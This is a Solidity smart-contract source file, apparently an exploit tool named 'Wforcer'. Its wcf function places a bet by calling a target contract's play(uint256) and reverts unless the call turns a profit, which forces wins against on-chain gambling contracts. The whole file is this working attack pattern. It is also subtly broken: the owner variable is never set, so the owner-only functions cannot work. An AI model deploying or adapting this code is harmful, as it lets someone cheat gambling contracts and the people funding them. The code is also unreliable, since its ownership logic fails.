pragma solidity ^0.4.11;

contract Wforcer {
    address owner;

    function () payable {}
    function withdraw() {
      require(msg.sender == owner);
      require(this.balance > 0);
      owner.transfer(this.balance);
    }
    function kill() {
      if (msg.sender == owner) suicide(owner);
    }
    function wcf(address target, uint256 a) payable {
      require(msg.sender == owner);

      uint startBalance = this.balance;
      target.call.value(msg.value)(bytes4(keccak256("play(uint256)")), a);
      if (this.balance <= startBalance) revert();
      owner.transfer(this.balance);
    }
}

